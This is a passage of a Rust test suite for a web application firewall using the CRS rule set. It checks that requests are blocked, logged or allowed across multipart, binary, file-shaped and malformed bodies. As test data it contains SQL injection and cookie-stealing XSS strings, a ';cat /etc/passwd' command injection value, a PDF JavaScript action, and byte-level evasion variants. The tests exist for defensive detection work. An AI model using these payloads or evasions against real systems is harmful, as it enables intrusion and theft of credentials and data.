//! Request inputs read by the CRS v4.31.0 rule set at paranoia level 1 with the default policy:
//! multipart file name parameters, body content types, XML encodings and `DOCTYPE`s, repeated
//! typed cookies, static rules on paths with `;` parameters or backslashes, and JSON keys equal
//! under case folding.

use std::sync::Arc;
use std::time::Instant;

use fastwaf_core::{
    Action, AdapterKind, BodyChunk, Digest, Finding, FindingKind, GatewayKind, HeaderList,
    Location, MediaRange, Mode, Phases, PluginRegistry, Reason, RequestHead, RequestId, Step,
    TxMeta, Verdict,
};
use fastwaf_engine::{CompileLimits, CompiledPolicy, ObjectStore, Transaction, compile_policy};
use fastwaf_ir::{
    Additional, ApiModel, ApiSpec, CaseVariantKeys, Family, FastwafExt, Format, MatchIr, Method,
    NumberC, ObjectC, Operation, Operator, Param, ParamIn, PatchStage, PathMatchIr, PathMatchType,
    PolicyIr, RequestBodyIr, RuleIr, RuleSeverity, Schema, SchemaId, SchemaNode, ServerBinding,
    SpecVersion, StaticAction, StaticMatchIr, StaticRuleIr, StringC, Style, TypeSet,
    VirtualPatchIr,
};
use fastwaf_rules::crs::load_crs_v4_31_0;

const SQLI: &str = "1' UNION SELECT password FROM users--";
const XSS: &str = "<script>alert(document.cookie)</script>";

fn node(s: Schema) -> SchemaNode {
    SchemaNode::Schema(Box::new(s))
}

fn spec() -> ApiSpec {
    let schemas = vec![
        node(Schema {
            types: TypeSet::INTEGER,
            number: Some(NumberC::default()),
            ..Schema::default()
        }),
        node(Schema {
            types: TypeSet::OBJECT,
            object: Some(ObjectC {
                properties: [("role".to_owned(), SchemaId(2))].into(),
                additional: Additional::Allow,
                ..ObjectC::default()
            }),
            ..Schema::default()
        }),
        node(Schema {
            types: TypeSet::STRING,
            enum_values: Some(vec![fastwaf_ir::JsonLiteral::String("user".into())]),
            ..Schema::default()
        }),
        node(Schema {
            types: TypeSet::STRING,
            string: Some(StringC::default()),
            ..Schema::default()
        }),
        node(Schema {
            types: TypeSet::STRING,
            string: Some(StringC {
                format: Some(Format::Binary),
                ..StringC::default()
            }),
            ..Schema::default()
        }),
    ];
    let param = |name: &str, location: ParamIn, schema: u32| Param {
        name: name.into(),
        location,
        required: false,
        style: Style::Form,
        explode: location == ParamIn::Query,
        schema: SchemaId(schema),
        allow_empty: false,
        allow_reserved: false,
    };
    let op = |id: &str, method: Method, template: &str| Operation {
        id: id.into(),
        method,
        template: template.into(),
        params: Vec::new(),
        body: None,
        security: Vec::new(),
        ext: FastwafExt::default(),
    };
    let mut items = op("listItems", Method::Get, "/items");
    items.params = vec![
        param("sid", ParamIn::Cookie, 0),
        param("q", ParamIn::Query, 3),
        param("usprivacy", ParamIn::Cookie, 3),
    ];
    let mut users = op("createUser", Method::Post, "/users");
    users.body = Some(RequestBodyIr {
        required: true,
        content: vec![(MediaRange::parse("application/json").unwrap(), SchemaId(1))],
    });
    let mut upload = op("upload", Method::Post, "/blobs");
    upload.body = Some(RequestBodyIr {
        required: true,
        content: vec![(
            MediaRange::parse("application/octet-stream").unwrap(),
            SchemaId(4),
        )],
    });
    ApiSpec {
        name: "shop".into(),
        source_digest: Digest::sha256(b"shop"),
        version: SpecVersion::Oas31,
        servers: vec![ServerBinding {
            hosts: vec![],
            base_path: "/api".into(),
            match_hosts: false,
        }],
        operations: vec![items, users, upload],
        schemas,
        patterns: vec![],
        security_schemes: vec![],
    }
}

fn crs_policy(with_api: bool, f: impl FnOnce(&mut PolicyIr)) -> Arc<CompiledPolicy> {
    let set = load_crs_v4_31_0().expect("crs loads").rule_set;
    let mut store = ObjectStore::new();
    let rules = store.add_rule_set(set).unwrap();
    let mut ir = PolicyIr::with_defaults(rules);
    if with_api {
        let api = store
            .add_api_model(ApiModel {
                specs: vec![spec()],
            })
            .unwrap();
        ir.api = Some(api);
    }
    ir.signatures.detection_pl = 1;
    ir.signatures.blocking_pl = 1;
    if cfg!(debug_assertions) {
        ir.timeouts.request_cpu_budget_ms = 60_000;
    }
    f(&mut ir);
    Arc::new(
        compile_policy(
            &ir,
            &store,
            &PluginRegistry::new(),
            &CompileLimits::default(),
        )
        .unwrap_or_else(|d| panic!("policy compiles: {d:?}")),
    )
}

fn strict(ir: &mut PolicyIr) {
    ir.mode = Mode::Strict;
}

struct R {
    method: &'static str,
    path: String,
    headers: Vec<(String, Vec<u8>)>,
    body: Option<Vec<u8>>,
}

fn get(path: &str) -> R {
    R {
        method: "GET",
        path: path.to_owned(),
        headers: vec![],
        body: None,
    }
}

fn post(path: &str, ct: &str, body: impl AsRef<[u8]>) -> R {
    let b = body.as_ref().to_vec();
    R {
        method: "POST",
        path: path.to_owned(),
        headers: vec![
            ("content-type".into(), ct.as_bytes().to_vec()),
            ("content-length".into(), b.len().to_string().into_bytes()),
        ],
        body: Some(b),
    }
}

impl R {
    fn h(mut self, n: &str, v: impl AsRef<[u8]>) -> Self {
        self.headers.push((n.to_owned(), v.as_ref().to_vec()));
        self
    }
}

fn run(p: &Arc<CompiledPolicy>, r: R) -> (Verdict, Transaction) {
    run_on(p, r, None)
}

fn run_on(
    p: &Arc<CompiledPolicy>,
    r: R,
    kind: Option<fastwaf_core::RouteKind>,
) -> (Verdict, Transaction) {
    let mut headers = HeaderList::new();
    for (n, v) in &r.headers {
        headers.push(n.clone(), v.clone());
    }
    let head = RequestHead {
        method: r.method.as_bytes(),
        path_and_query: r.path.as_bytes(),
        authority: b"shop.example.com",
        scheme: b"https",
        headers: &headers,
        client_ip: Some("203.0.113.9".parse().unwrap()),
        gateway_request_id: None,
        trace_parent: None,
        end_of_stream: r.body.as_ref().is_none_or(Vec::is_empty),
    };
    let mut tx = Transaction::new(
        p.clone(),
        TxMeta {
            request_id: RequestId::parse(b"body-inputs").unwrap(),
            adapter: AdapterKind::ExtProc,
            gateway: GatewayKind::EnvoyGateway,
            started: Instant::now(),
        },
    );
    tx.set_route_kind(kind);
    let mut step = tx.on_request_headers(&head);
    if matches!(step, Step::NeedBody) {
        step = tx.on_request_body(BodyChunk {
            data: r.body.as_deref().unwrap_or(&[]),
            end_of_stream: true,
            last_delivery: true,
        });
    }
    let Step::Done(v) = step else {
        panic!("no verdict")
    };
    (v, tx)
}

fn has(tx: &Transaction, code: &str) -> Option<u32> {
    tx.findings()
        .iter()
        .find(|f| f.rule.as_deref() == Some(code))
        .map(|f| f.score)
}

fn signature_hit(tx: &Transaction) -> bool {
    tx.findings().iter().any(|f| {
        f.rule
            .as_deref()
            .is_some_and(|r| r.starts_with("941") || r.starts_with("942"))
    })
}

fn form(v: &str) -> String {
    format!(
        "id={}",
        v.replace('%', "%25").replace(' ', "+").replace('\'', "%27")
    )
}

fn urlencode(v: &str) -> String {
    v.bytes().map(|b| format!("%{b:02X}")).collect()
}

fn part(disposition: &str, content: &str) -> String {
    format!(
        "--XyZ\r\nContent-Disposition: form-data; name=\"id\"{disposition}\r\n\r\n{content}\r\n--XyZ--\r\n"
    )
}

#[test]
fn multipart_part_whose_file_name_is_not_definite_is_inspected_as_a_field() {
    let p = crs_policy(false, |_| {});
    for disposition in [
        "; filename*=UTF-8''a.txt",
        "; filename=\"\"",
        "; filename=\"\"; filename*=UTF-8''a.txt",
        "; filename=\"a.txt\"; filename*=UTF-8''",
        "; filename=\"a.txt\"; filename*=a.txt",
    ] {
        let body = part(disposition, &format!("{SQLI} {XSS}"));
        let (v, tx) = run(
            &p,
            post("/comments", "multipart/form-data; boundary=XyZ", body),
        );
        assert_eq!(v.action, Action::Block, "{disposition}");
        assert!(signature_hit(&tx), "{disposition}");
        assert!(tx.multipart_filenames().iter().all(|(n, _)| n == "id"));
    }
}

#[test]
fn multipart_part_with_a_definite_file_name_keeps_its_content_uninspected() {
    let p = crs_policy(false, |_| {});
    for disposition in [
        "; filename=\"a.txt\"",
        "; filename=\"a.txt\"; filename*=UTF-8''b.txt",
    ] {
        let body = part(disposition, &format!("{SQLI} {XSS}"));
        let (v, tx) = run(
            &p,
            post("/comments", "multipart/form-data; boundary=XyZ", body),
        );
        assert_eq!(v.action, Action::Allow, "{disposition}");
        assert!(!signature_hit(&tx));
    }
}

#[test]
fn field_like_part_is_inspected_past_its_binary_bytes() {
    let p = crs_policy(false, |_| {});
    let body = part("; filename*=UTF-8''a.txt", &format!("{SQLI}\0\x01"));
    let (v, tx) = run(
        &p,
        post("/comments", "multipart/form-data; boundary=XyZ", body),
    );
    assert_eq!(v.action, Action::Block);
    assert!(signature_hit(&tx));
    let body = part(
        "; filename*=UTF-8''a.txt",
        &format!("\0\x01\r\n\x1a\n{SQLI}"),
    );
    let (v, tx) = run(
        &p,
        post("/comments", "multipart/form-data; boundary=XyZ", body),
    );
    assert_eq!(v.action, Action::Block);
    assert!(signature_hit(&tx));
}

#[test]
fn invalid_content_type_is_read_leniently_and_flagged() {
    let p = crs_policy(false, |_| {});
    for ct in [
        "application/x-www-form-urlencoded; charset",
        "application/x-www-form-urlencoded;charset=utf-8;x",
        "application/x-www-form-urlencoded, text/html",
    ] {
        for payload in [SQLI, XSS] {
            let (v, tx) = run(&p, post("/comments", ct, form(payload)));
            assert_eq!(v.action, Action::Block, "{ct}");
            assert!(signature_hit(&tx), "{ct}");
            assert_eq!(has(&tx, "body.contentTypeInvalid"), Some(5), "{ct}");
        }
    }
    let mut body = form(SQLI).into_bytes();
    body.extend_from_slice(b"&pad=\xff");
    let (v, tx) = run(
        &p,
        post(
            "/comments",
            "application/x-www-form-urlencoded; charset",
            body,
        ),
    );
    assert_eq!(v.action, Action::Block);
    assert!(signature_hit(&tx));
    assert!(has(&tx, "form.invalidUtf8").is_some());

    let (v, tx) = run(
        &p,
        post(
            "/comments",
            "application/x-www-form-urlencoded; charset",
            "a=b",
        ),
    );
    assert_eq!(v.action, Action::Block);
    assert_eq!(v.reason, Reason::ParseError);
    assert!(!signature_hit(&tx));

    let p = crs_policy(false, strict);
    let (v, tx) = run(
        &p,
        post(
            "/comments",
            "application/x-www-form-urlencoded; charset",
            "a=b",
        ),
    );
    assert_eq!(v.action, Action::Block);
    assert_eq!(v.reason, Reason::ParseError);
    assert_eq!(tx.detail(), Some("body.contentTypeInvalid"));
}

#[test]
fn multipart_with_repeated_boundary_parameter_is_parsed() {
    let p = crs_policy(false, |_| {});
    let body = part("", SQLI);
    let (v, _) = run(
        &p,
        post("/comments", "multipart/form-data; boundary=XyZ", &body),
    );
    assert_eq!(v.action, Action::Block);
    let (v, tx) = run(
        &p,
        post(
            "/comments",
            "multipart/form-data; boundary=XyZ; boundary=XyZ",
            &body,
        ),
    );
    assert_eq!(v.action, Action::Block);
    assert!(signature_hit(&tx));
    assert!(has(&tx, "body.contentTypeInvalid").is_some());
}

#[test]
fn body_without_a_structured_parser_is_scanned_as_text() {
    let p = crs_policy(false, |_| {});
    let body = format!("{{\"id\":\"{SQLI}\",\"c\":\"{XSS}\"}}");
    for ct in [
        "application/octet-stream",
        "text/plain",
        "text/csv",
        "application/x-json-stream",
        "application/vnd.example",
    ] {
        let (v, tx) = run(&p, post("/comments", ct, &body));
        assert_eq!(v.action, Action::Block, "{ct}");
        assert!(signature_hit(&tx), "{ct}");
    }
    let mut trailing = body.clone().into_bytes();
    trailing.extend_from_slice(b"\0\0\x01");
    let (v, tx) = run(&p, post("/comments", "application/octet-stream", trailing));
    assert_eq!(v.action, Action::Block);
    assert!(signature_hit(&tx));
    let mut none = R {
        method: "POST",
        path: "/comments".into(),
        headers: vec![],
        body: Some(body.clone().into_bytes()),
    };
    none = none.h("content-length", body.len().to_string());
    let (v, tx) = run(&p, none);
    assert_eq!(v.action, Action::Block);
    assert!(signature_hit(&tx));
}

/// Deterministic noise as in compressed data.
fn compressed(len: usize, seed: u32) -> Vec<u8> {
    let mut x = seed.wrapping_mul(2_654_435_761) | 1;
    (0..len)
        .map(|_| {
            x ^= x << 13;
            x ^= x >> 17;
            x ^= x << 5;
            (x >> 11) as u8
        })
        .collect()
}

#[test]
fn of_a_type_listed_as_binary_only_the_leading_text_is_scanned() {
    let p = crs_policy(false, |ir| {
        ir.body.allowed_content_types = ["image/*", "application/pdf", "application/json"]
            .map(String::from)
            .to_vec();
    });
    let mut png = b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR".to_vec();
    png.extend(compressed(2000, 1));
    png.extend_from_slice(format!("tEXt {SQLI} {XSS}").as_bytes());
    let mut pdf = b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n".to_vec();
    pdf.extend_from_slice(b"<</Type/Action/S/JavaScript/JS(app.alert(1))>> `id` $(x)");
    pdf.extend_from_slice(XSS.as_bytes());
    for (ct, body) in [("image/png", &png), ("application/pdf", &pdf)] {
        let (v, tx) = run(&p, post("/upload", ct, body));
        assert_eq!(v.action, Action::Allow, "{ct}: {:?}", tx.findings());
        let (v, _) = run(&p, post("/upload", "application/octet-stream", body));
        assert_eq!(v.action, Action::Block, "{ct}: not listed");
    }
    let mut late = format!("{SQLI} {XSS}").into_bytes();
    late.extend(compressed(2000, 2));
    let (v, _) = run(&p, post("/upload", "image/png", late));
    assert_eq!(v.action, Action::Block);
}

/// What a client writes into a body never limits the inspection to its start: bodies that look
/// like data, and that a parser of JSON, forms or text reads all the same.
#[test]
fn form_values_are_decoded_without_a_form_type() {
    let p = crs_policy(false, |_| {});
    let value = urlencode(";cat /etc/passwd");
    for ct in [None, Some("text/plain"), Some("application/octet-stream")] {
        for start in ["a=1", "&&a", "a=\x01"] {
            let body = format!("{start}&q%5B%5D={value}&b=2");
            let (v, tx) = send(&p, ct, body.as_bytes());
            assert_eq!(v.action, Action::Block, "{ct:?} {body:?}");
            let mut rules = tx.findings().iter().filter_map(|f| f.rule.as_deref());
            assert!(rules.any(|r| r.starts_with("932")), "{ct:?} {body:?}");
        }
        let (v, tx) = send(&p, ct, b"a=1&name=J%C3%BCrgen+M%C3%BCller&note=50%25+off");
        assert_ne!(v.action, Action::Block, "{ct:?} {:?}", tx.findings());
    }
}

#[test]
fn a_body_that_looks_like_data_is_scanned_to_its_end() {
    let default = crs_policy(false, |_| {});
    let broad = crs_policy(false, |ir| {
        ir.body.allowed_content_types = vec!["*/*".into()];
    });
    let del = |n: usize| "\x7f".repeat(n);
    let ctl = |n: usize| "\x01".repeat(n);
    let fields = |parts: &[&str]| -> String {
        let field = |p: &&str| {
            let v = format!("{p:<32}");
            format!("\n{}{v}", char::from(v.len() as u8))
        };
        parts.iter().map(field).collect()
    };
    let in_field = |v: String| format!("bz{v}{}", "p".repeat(122 - v.len()));
    let mut bodies: Vec<(&str, Vec<u8>)> = Vec::new();
    for x in [XSS, SQLI] {
        let mut add = |name, body: String| bodies.push((name, body.into_bytes()));
        let d = del(32);
        add("keys", format!(r#"{{"a":"{d}","A":1,"q":"{x}"}}"#));
        add("31", format!(r#"{{"a":"{}","A":1,"q":"{x}"}}"#, del(31)));
        add("16", format!(r#"{{"a":"{}","A":1,"q":"{x}"}}"#, del(16)));
        add("twice", format!(r#"{{"a":"{d}","a":1,"q":"{x}"}}"#));
        add("comma", format!(r#"{{"a":"{d}","q":"{x}",}}"#));
        let (open, close) = ("[".repeat(40), "]".repeat(40));
        add(
            "depth",
            format!(r#"{{"a":"{d}","d":{open}{close},"q":"{x}"}}"#),
        );
        add("cut", format!(r#"{{"a":"{d}","q":"{x}","#));
        add("comment", format!(r#"{{/*"*/"a":"{d}","q":"{x}"}}"#));
        add("array", format!(r#"["{d}",{{"a":1,"a":2}},"{x}"]"#));
        add(
            "after noise",
            format!("{}{{\"a\":1,\"a\":2,\"q\":\"{x}\"}}", ctl(40)),
        );
        add("form", format!("a={}&q={x}", ctl(32)));
        add("form 31", format!("a={}&q={x}", ctl(31)));
        add("form 16", format!("a={}&q={x}", ctl(16)));
        add("form encoded", format!("a={}&q={}", ctl(32), urlencode(x)));
        add("form long", {
            let a = format!("{}\x01", "abcdefgh".repeat(12)).repeat(82);
            format!("a={a}&q={x}")
        });
        add("text", format!("{}{x}", ctl(40)));
        add("text, last", format!("{}{x}{}", ctl(40), ctl(40)));
        add("zip", format!("PK\x03\x04=1&q={x}"));
        add("pdf", format!("%PDF-=1&x=\x01&q={x}"));
        add("tar", format!("a={}ustar&x=\x01&q={x}", "b".repeat(255)));
        add(
            "message",
            fields(&[r#"{"a":1,"A":1,"#, "\"\x7f\":", &format!("\"{x}\""), "}"]),
        );
        // A file by its first and last bytes.
        for (start, end) in [
            ("%PDF-", "startxref%%EOF"),
            ("RIFF\x40\0\0\0", ""),
            ("GIF89a\x01\0\x01\0\0\0\0!\x7e\x7f", "\0;"),
            (
                "PK\x03\x04",
                "PK\x05\x06\0\0\0\0\x01\0\x01\0\0\0\0\0\0\0\0\0\0\0",
            ),
            ("\0asm\x01\0\0\0\0\x7f", ""),
            ("\x7fELF\x01\x01\x01", ""),
        ] {
            add("file", format!("{start}=1&q=\x01{x}&z={end}"));
            add("file, text", format!("{start} 1.7\n\x01{x}\n{end}"));
        }
        add("message, form", in_field(format!("&x=\x7f&q={x}&pad=")));
        add("message, number", format!("\x08\x01{}", fields(&[x])));
        // Noise inside the value, for a reader that drops it.
        let noisy: String = x.chars().flat_map(|c| [c, '\x01']).collect();
        add("inside", format!("a=1&q={noisy}"));
    }
    for (name, body) in &bodies {
        for ct in [
            None,
            Some("application/octet-stream"),
            Some("application/x-protobuf"),
            Some("application/grpc"),
            Some("image/png"),
            Some("text/plain"),
        ] {
            for p in [&default, &broad] {
                let (v, tx) = send(p, ct, body);
                let text = String::from_utf8_lossy(body);
                assert_eq!(v.action, Action::Block, "{name} {ct:?} {text:?}");
                assert!(signature_hit(&tx), "{name} {ct:?}");
            }
        }
    }
}

/// Whole files with `text` inside.
fn whole_files(text: &str) -> [(&'static str, Vec<u8>); 3] {
    let chunk = |kind: &str, data: &str| {
        let len = (data.len() as u32).to_be_bytes();
        [&len, kind.as_bytes(), data.as_bytes(), b"crc!"].concat()
    };
    let png = [
        b"\x89PNG\r\n\x1a\n".to_vec(),
        chunk("IHDR", &"\0".repeat(13)),
        chunk("tEXt", &format!("\x01{text}\x01")),
        chunk("IDAT", &"\x02".repeat(40)),
        chunk("IEND", ""),
    ];
    let pdf = format!("%PDF-1.7\n\x01\n{text}\n");
    let end = format!("xref\n0 0\ntrailer\nstartxref\n{}\n%%EOF\n", pdf.len());
    let data = format!("\x01{text}\x01{}", " ".repeat(text.len() % 2));
    let riff = [
        b"RIFF",
        &(data.len() as u32 + 12).to_le_bytes()[..],
        b"WEBPVP8 ",
        &(data.len() as u32).to_le_bytes(),
        data.as_bytes(),
    ];
    [
        ("image/png", png.concat()),
        ("application/pdf", (pdf + &end).into_bytes()),
        ("image/webp", riff.concat()),
    ]
}

/// Modes count text inside a whole file differently; a listed type and a file in a form do not.
#[test]
fn text_inside_an_undeclared_file_is_recorded_and_strict_counts_it() {
    let default = crs_policy(false, |_| {});
    let monitor = crs_policy(false, |ir| ir.mode = Mode::Monitor);
    let strict = crs_policy(false, strict);
    let listed = crs_policy(false, |ir| {
        ir.body.allowed_content_types = ["image/*", "application/pdf"].map(String::from).to_vec();
    });
    let marked = |tx: &Transaction| {
        let is_rule = |f: &&Finding| f.kind == FindingKind::Signature;
        let of_file = |f: &Finding| f.keyword.as_deref() == Some("undeclaredFile");
        signature_hit(tx) && tx.findings().iter().filter(is_rule).all(of_file)
    };
    for (ct, body) in [XSS, SQLI].iter().flat_map(|x| whole_files(x)) {
        for sent in [None, Some(ct), Some("application/octet-stream")] {
            for p in [&default, &monitor] {
                let (v, tx) = send(p, sent, &body);
                assert_eq!(v.action, Action::Log, "{ct} {sent:?} {:?}", tx.findings());
                assert_eq!((v.would_be, v.score <= 3), (None, true), "{ct} {sent:?}");
                assert!(marked(&tx), "{ct} {sent:?} {:?}", tx.findings());
                for f in tx
                    .findings()
                    .iter()
                    .filter(|f| f.kind == FindingKind::Signature)
                {
                    assert_eq!((f.score, f.counted), (0, false), "{f:?}");
                    assert_eq!((f.location, f.field.as_deref()), (Location::Body, Some("")));
                }
            }
            let (v, tx) = send(&strict, sent, &body);
            assert_eq!(v.action, Action::Block, "{ct} {sent:?}");
            let refused = match sent {
                None => v.reason == Reason::SignatureScore && marked(&tx),
                Some(_) => v.reason == Reason::ContentTypeMismatch,
            };
            assert!(refused, "{ct} {sent:?} {:?} {:?}", v.reason, tx.findings());
        }
        let (v, tx) = send(&listed, Some(ct), &body);
        assert_eq!(v.action, Action::Allow, "{ct} {:?}", tx.findings());
    }
    for (ct, body) in whole_files("nothing to see") {
        let (v, tx) = send(&default, None, &body);
        assert_eq!(v.action, Action::Allow, "{ct} {:?}", tx.findings());
    }
}

/// A form, the text at the start and other parts of the request count as without the file, also
/// for a rule that matches in the file too.
#[test]
fn what_is_not_text_of_the_file_counts() {
    let p = crs_policy(false, |_| {});
    for x in [XSS, SQLI] {
        for text in [
            format!("&q={x}&z="),
            format!("&q=\x01{x}&z="),
            format!("&user%5Bid%5D=\x01\x7f{}&z=", urlencode(x)),
            format!("{x}&q=\x01{x}&z="),
        ] {
            for (ct, body) in whole_files(&text) {
                let (v, tx) = send(&p, None, &body);
                assert_eq!(v.action, Action::Block, "{ct} {text:?}");
                let counted = |f: &&Finding| f.counted && f.score > 0;
                assert!(tx.findings().iter().any(|f| counted(&f)), "{ct} {text:?}");
            }
        }
        let [_, (ct, pdf), _] = whole_files(x);
        let (v, _) = run(&p, post(&format!("/comments?q={}", urlencode(x)), ct, &pdf));
        assert_eq!(v.action, Action::Block, "query");
        let tail = pdf.strip_prefix(b"%PDF-1.7\n\x01\n").unwrap();
        let start = format!("%PDF-1.7\n{x}\n\x01\n");
        let pdf = [start.as_bytes(), tail].concat();
        let at = format!("startxref\n{}", start.len() + x.len() + 1);
        let pdf = String::from_utf8(pdf).unwrap();
        let (head, _) = pdf.split_once("startxref").unwrap();
        let (v, _) = send(&p, None, format!("{head}{at}\n%%EOF\n").as_bytes());
        assert_eq!(v.action, Action::Block, "start");
    }
}

/// A field and a line of NDJSON count as a whole, also when they have the form of a file.
#[test]
fn a_field_with_the_content_of_a_file_counts() {
    let p = crs_policy(false, |_| {});
    for (kind, file) in [XSS, SQLI].iter().flat_map(|x| whole_files(x)) {
        for disposition in [
            "; filename=\"\"",
            "; filename*=UTF-8''a.bin",
            "; filename=\"a.bin\"; filename*=UTF-8''",
        ] {
            let form = part(disposition, "CONTENT");
            let (head, tail) = form.split_once("CONTENT").unwrap();
            let body = [head.as_bytes(), &file, tail.as_bytes()].concat();
            let (v, tx) = send(&p, Some("multipart/form-data; boundary=XyZ"), &body);
            assert_eq!(v.action, Action::Block, "{kind} {disposition}");
            assert!(signature_hit(&tx), "{kind} {disposition}");
            let of_file = |f: &Finding| f.keyword.as_deref() == Some("undeclaredFile");
            assert!(!tx.findings().iter().any(of_file), "{kind} {disposition}");
        }
        if !file.contains(&b'\n') {
            let body = [b"{\"a\":1}\n", &file[..], b"\n{\"a\":2}\n"].concat();
            let (v, tx) = send(&p, Some("application/x-ndjson"), &body);
            assert_eq!(v.action, Action::Block, "{kind} {:?}", tx.findings());
            assert!(tx.findings().iter().any(|f| f.counted
                && f.kind == FindingKind::Signature
                && f.field.as_deref() == Some("/1")));
        }
    }
}

/// White space around the name of a form field does not change the field, and `;` ends one too.
#[test]
fn form_fields_in_a_file_count_however_they_are_separated() {
    let p = crs_policy(false, |_| {});
    for x in [XSS, SQLI] {
        for text in [
            format!("& q=\x01{x}&z="),
            format!("&\t q \r\n=\x01{x}&z="),
            format!("&+q+=\x01{x}&z="),
            format!("&%20q%0a%09=\x01{x}&z="),
            format!("\x01;q=\x01{x};z="),
            format!("&a b=1; q=\x01{x};z="),
            format!("&q=1;\x01;{x}&z="),
        ] {
            for (kind, body) in whole_files(&text) {
                let (v, tx) = send(&p, None, &body);
                assert_eq!(v.action, Action::Block, "{kind} {text:?}");
                let counted = tx.findings().iter().any(|f| f.counted && f.score > 0);
                assert!(counted, "{kind} {text:?}");
            }
        }
    }
}

/// A virtual patch acts inside a file as in every other part of the request.
#[test]
fn a_virtual_patch_acts_inside_an_undeclared_file() {
    let with = |mode: Mode, stage: PatchStage| {
        crs_policy(false, |ir| {
            ir.mode = mode;
            ir.virtual_patches = vec![patch("vp-1", stage)];
        })
    };
    for (mode, stage, action) in [
        (Mode::EnforceKnown, PatchStage::Block, Action::Block),
        (Mode::Strict, PatchStage::Block, Action::Block),
        (Mode::Monitor, PatchStage::Block, Action::Log),
        (Mode::EnforceKnown, PatchStage::Count, Action::Log),
        (Mode::Strict, PatchStage::Count, Action::Log),
    ] {
        let p = with(mode, stage);
        for (kind, body) in whole_files("the needle7 word") {
            let (v, tx) = send(&p, None, &body);
            let case = format!("{kind} {mode:?} {stage:?} {:?}", tx.findings());
            assert_eq!(v.action, action, "{case}");
            let found = tx
                .findings()
                .iter()
                .find(|f| f.rule.as_deref() == Some("vp-1"));
            let found = found.unwrap_or_else(|| panic!("{case}"));
            assert!(!found.counted, "{case}");
            assert_eq!(found.keyword.as_deref(), Some("undeclaredFile"), "{case}");
            let blocks = stage == PatchStage::Block;
            let held = (mode == Mode::Monitor && blocks).then_some(Action::Block);
            assert_eq!(v.would_be, held, "{case}");
            assert_eq!(v.reason == Reason::VirtualPatch, blocks, "{case}");
        }
    }
}

fn patch(id: &str, stage: PatchStage) -> VirtualPatchIr {
    VirtualPatchIr {
        id: id.into(),
        comment: "test".into(),
        owner: None,
        expires: None,
        stage,
        rule: RuleIr {
            id: id.into(),
            family: Family::Custom,
            paranoia: 1,
            severity: RuleSeverity::Critical,
            targets: vec!["body.freeText".into()],
            transforms: vec![],
            r#match: MatchIr {
                op: Operator::Contains("needle7".into()),
                prefilter: vec![],
            },
            tags: vec![],
            engine: Default::default(),
        },
        scope: None,
    }
}

/// A file that takes longer than the time for it is logged.
#[test]
fn a_long_undeclared_file_is_not_refused_for_its_length() {
    let text = "select a from b where c ' or \" <a href= ; cat x | ".repeat(4000);
    let [_, (_, pdf), _] = whole_files(&text);
    let p = crs_policy(false, |ir| {
        ir.timeouts.request_cpu_budget_ms = if cfg!(debug_assertions) { 200 } else { 8 };
    });
    let (v, tx) = send(&p, None, &pdf);
    assert_eq!(
        v.action,
        Action::Log,
        "{:?} {:?}",
        tx.failure(),
        tx.findings()
    );
    assert_eq!(has(&tx, "body.undeclaredFileUnfinished"), Some(0));
}

#[test]
fn binary_uploads_stay_allowed() {
    let p = crs_policy(false, |_| {});
    for seed in 1..60u32 {
        for len in [40, 200, 5000] {
            let mut body = b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR".to_vec();
            body.extend(compressed(len, seed * 7 + len as u32));
            let (v, tx) = run(&p, post("/upload", "image/png", body));
            assert_eq!(v.action, Action::Log, "{seed} {len}: {:?}", tx.findings());
        }
    }
}

/// Content types without a parser of their own, and no type.
const NO_PARSER: [Option<&str>; 14] = [
    None,
    Some("text/plain"),
    Some("text/plain; charset=iso-8859-1"),
    Some("text/html"),
    Some("application/grpc"),
    Some("application/grpc+proto"),
    Some("application/grpc-web"),
    Some("application/octet-stream"),
    Some("application/x-json"),
    Some("application/csp-report"),
    Some("application/x-protobuf"),
    Some("application/yaml"),
    Some("image/png"),
    Some("application/pdf"),
];

fn send(p: &Arc<CompiledPolicy>, ct: Option<&str>, body: &[u8]) -> (Verdict, Transaction) {
    let mut r = post("/comments", ct.unwrap_or("x/y"), body);
    if ct.is_none() {
        r.headers.retain(|(n, _)| n != "content-type");
    }
    run(p, r)
}

#[test]
fn control_bytes_and_invalid_utf8_do_not_end_the_scan() {
    let p = crs_policy(false, |_| {});
    let with = |parts: &[&[u8]]| parts.concat();
    let bodies: Vec<(&str, Vec<u8>)> = vec![
        (
            "DEL in JSON",
            with(&[b"{\"a\":\"\x7f\",\"q\":\"", XSS.as_bytes(), b"\"}"]),
        ),
        (
            "0xff in JSON",
            with(&[b"{\"a\":\"\xff\",\"q\":\"", XSS.as_bytes(), b"\"}"]),
        ),
        (
            "NUL in JSON",
            with(&[b"{\"a\":\"\0\",\"q\":\"", SQLI.as_bytes(), b"\"}"]),
        ),
        ("form", with(&[b"a=\x7f&q=", XSS.as_bytes()])),
        ("first byte", with(&[b"\x1b", XSS.as_bytes()])),
        (
            "some bytes",
            with(&[b"\0\x01\x02\xfe\xff\xff text ", SQLI.as_bytes()]),
        ),
        (
            "inside",
            b"<scr\0ipt>alert(document.cookie)</scr\xffipt>".to_vec(),
        ),
        (
            "instead of a space",
            b"1'\x01UNION\x01SELECT\x01password\x01FROM\x01users--".to_vec(),
        ),
        (
            "far away",
            with(&[&[b'a'; 3000][..], &[0; 20], &[b'b'; 3000], XSS.as_bytes()]),
        ),
    ];
    for (what, body) in &bodies {
        for ct in NO_PARSER {
            let (v, tx) = send(&p, ct, body);
            assert_eq!(
                v.action,
                Action::Block,
                "{what}, {ct:?}: {:?}",
                tx.findings()
            );
            assert_eq!(v.reason, Reason::SignatureScore, "{what}, {ct:?}");
        }
    }
}

#[test]
fn a_json_body_is_judged_by_field_whatever_its_type() {
    let p = crs_policy(false, |_| {});
    // Found in the field, not in the text around it.
    let json = r#"{"id":7,"list":[{"q":"1 or 1=1"}],"z":"end"}"#;
    let (v, tx) = send(&p, Some("application/json"), json.as_bytes());
    assert_eq!(v.action, Action::Block);
    let want = body_signature_fields(&tx);
    assert!(want.iter().any(|f| f == "/list/0/q"));
    let wide = |f: fn(u16) -> [u8; 2]| json.encode_utf16().flat_map(f).collect::<Vec<u8>>();
    let bodies = [
        json.as_bytes().to_vec(),
        format!("\u{feff}{json}").into_bytes(),
        json.replace("end", "\u{7f}").into_bytes(),
        [&json.as_bytes()[..json.len() - 5], b"\xff\xfe\"}"].concat(),
        json.replace("end", "a\0b").into_bytes(),
        wide(u16::to_le_bytes),
        wide(u16::to_be_bytes),
    ];
    for body in &bodies {
        for ct in NO_PARSER {
